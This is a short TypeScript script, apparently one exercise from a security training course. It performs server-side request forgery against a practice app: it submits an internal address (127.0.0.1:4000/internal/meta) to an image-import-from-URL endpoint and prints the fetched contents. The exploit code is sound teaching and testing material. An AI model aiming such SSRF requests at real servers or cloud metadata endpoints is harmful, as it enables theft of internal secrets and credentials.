// Day 7 · Break it: point "import image from link" at an internal address (SSRF).
// Usage: npm run attack:day07-ssrf
import { start } from "./lib";
import { loginAs, request } from "../checks/lib/http";

async function main() {
  start("Day 7 · SSRF through image import");
  const seller = await loginAs("seller");
  const url = "http://127.0.0.1:4000/internal/meta";
  const reply = await request("/api/uploads/from-url", { method: "POST", body: { url }, session: seller, timeoutMs: 10000 });
  console.log(`Imported ${url} → ${reply.status}\n`);
  console.log(reply.json?.preview ?? reply.text);
  console.log("\nThe server fetched a private address and showed us its secrets. On a cloud server this is how keys get stolen.");
  process.exit(0);
}

main();
